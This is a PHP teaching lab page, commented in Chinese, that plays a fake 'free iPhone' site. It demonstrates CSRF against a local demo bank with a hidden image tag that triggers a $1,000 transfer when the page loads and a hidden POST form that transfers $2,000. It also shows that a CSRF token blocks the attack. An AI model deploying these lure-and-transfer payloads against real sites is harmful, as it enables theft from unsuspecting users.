<?php
/**
 * CSRF 教學實作 - 外部惡意網站 (Port 8001)
 * Kali VM 啟動指令: php -S 0.0.0.0:8001 -t evil
 * Client http://172.16.8.131.nip.io:8001/
 */

// 請填入 Kali VM 的真實 IP (Windows VM 連線用)
$kali_ip  = "172.16.8.131"; 
$bank_url = "http://{$kali_ip}:8000/";

$step = $_GET['step'] ?? 'menu';
?>
<!DOCTYPE html>
<html lang="zh-TW">
<head>
    <meta charset="UTF-8">
    <title>免費領取 iPhone (Port 8001 惡意網站)</title>
    <style>
        body { font-family: system-ui, -apple-system, sans-serif; background: #fff1f2; color: #1e293b; margin: 0; padding: 20px; }
        .container { max-width: 700px; margin: 0 auto; background: #fff; border-radius: 12px; box-shadow: 0 4px 12px rgba(225,29,72,0.12); overflow: hidden; border: 2px solid #fecdd3; }
        .header { background: #e11d48; color: #fff; padding: 16px 24px; }
        .content { padding: 24px; }
        .card { background: #f8fafc; border: 1px dashed #fb7185; border-radius: 8px; padding: 18px; margin-bottom: 16px; }
        .btn { display: inline-block; padding: 10px 18px; background: #e11d48; color: #fff; border: none; border-radius: 6px; cursor: pointer; text-decoration: none; font-size: 14px; font-weight: bold; }
        .btn:hover { background: #be123c; }
        .btn-dark { background: #0f172a; }
        pre { background: #0f172a; color: #fda4af; padding: 12px; border-radius: 6px; overflow-x: auto; font-size: 12px; }
        .nav a { margin-right: 10px; font-size: 13px; color: #e11d48; font-weight: bold; text-decoration: none; }
    </style>
</head>
<body>
<div class="container">
    <div class="header">
        <h2 style="margin:0;">🎁 恭喜獲得免費 iPhone 抽獎資格！</h2>
        <small>攻擊目標銀行: <?= htmlspecialchars($bank_url) ?> (外部惡意網站 — Cross-Site 跨站環境)</small>
    </div>

    <div class="content">
        <div class="nav" style="margin-bottom: 20px; padding-bottom: 10px; border-bottom: 1px solid #ffe4e6;">
            <a href="?step=img">▶ 情境一/三：隱藏 &lt;img&gt; 攻擊</a>
            <a href="?step=post">▶ 情境二：隱藏 POST 表單攻擊</a>
        </div>

        <?php if ($step === 'img'): ?>
            <div class="card">
                <h3 style="margin-top:0;">【攻擊手法：放入隱藏圖片】</h3>
                <p style="font-size:14px;">這個頁面已經偷偷嵌入了以下 HTML 標籤，<strong>只要打開這個網頁</strong>，瀏覽器就會自動對銀行發送 GET 轉帳請求：</p>
                <pre>&lt;img src="<?= $bank_url ?>?action=transfer&amp;to=hacker_evil&amp;amount=1000"
     width="0" height="0" style="display:none;" /&gt;</pre>

                <!-- 真實觸發的隱藏圖片標籤 -->
                <img src="<?= $bank_url ?>?action=transfer&to=hacker_evil&amount=1000" width="0" height="0" style="display:none;" alt="" referrerpolicy="no-referrer">

                <p style="font-size:13px; color:#be123c; font-weight:bold;">
                    ✅ 隱藏的 &lt;img&gt; 標籤已在此刻載入！請回到 Port 8000 (銀行分頁) 重新整理，看看餘額與交易紀錄發生了什麼事！
                </p>
                <a href="<?= $bank_url ?>" target="_blank" class="btn btn-dark">前往銀行 (Port 8000) 查看結果</a>
            </div>

        <?php elseif ($step === 'post'): ?>
            <div class="card">
                <h3 style="margin-top:0;">【攻擊手法：偽造 POST 表單】</h3>
                <p style="font-size:14px;">就算銀行改用 <strong>POST</strong>，只要沒有 CSRF Token，外部網頁一樣可以埋藏一個隱藏表單，並用按鈕誘騙點擊（或用 JS 自動送出）：</p>
                <pre>&lt;form action="<?= $bank_url ?>" method="POST"&gt;
  &lt;input type="hidden" name="action" value="transfer"&gt;
  &lt;input type="hidden" name="to" value="hacker_evil"&gt;
  &lt;input type="hidden" name="amount" value="2000"&gt;
  &lt;button type="submit"&gt;點我領取 iPhone！&lt;/button&gt;
&lt;/form&gt;</pre>

                <!-- 真實可執行的惡意 POST 表單 -->
                <form action="<?= $bank_url ?>" method="POST">
                    <input type="hidden" name="action" value="transfer">
                    <input type="hidden" name="to" value="hacker_evil">
                    <input type="hidden" name="amount" value="2000">
                    <button type="submit" class="btn">🎁 點我立即領取獎品！(送出惡意 POST)</button>
                </form>
            </div>

        <?php else: ?>
            <p>請點擊上方連結，分別測試三種 CSRF 教學情境：</p>
            <ol style="font-size:14px; line-height:1.8;">
                <li><strong>情境一（GET 漏洞）</strong>：銀行切到「情境一」並登入 → 點擊上方「隱藏 &lt;img&gt; 攻擊」→ 回到銀行重整，會看到被盜轉 <code>$1,000</code>。</li>
                <li><strong>情境二（POST 漏洞）</strong>：銀行切到「情境二」→ 點擊上方「隱藏 POST 表單攻擊」→ 按下領獎按鈕，會直接跳回銀行並被盜轉 <code>$2,000</code>。</li>
                <li><strong>情境三（CSRF Token 防禦）</strong>：銀行切到「情境三」→ 再次點擊「隱藏 &lt;img&gt; 攻擊」→ 回到銀行重整，會看到紀錄顯示<strong>「缺少或無效的 CSRF Token (已攔截)」</strong>。</li>
            </ol>
        <?php endif; ?>
    </div>
</div>
</body>
</html>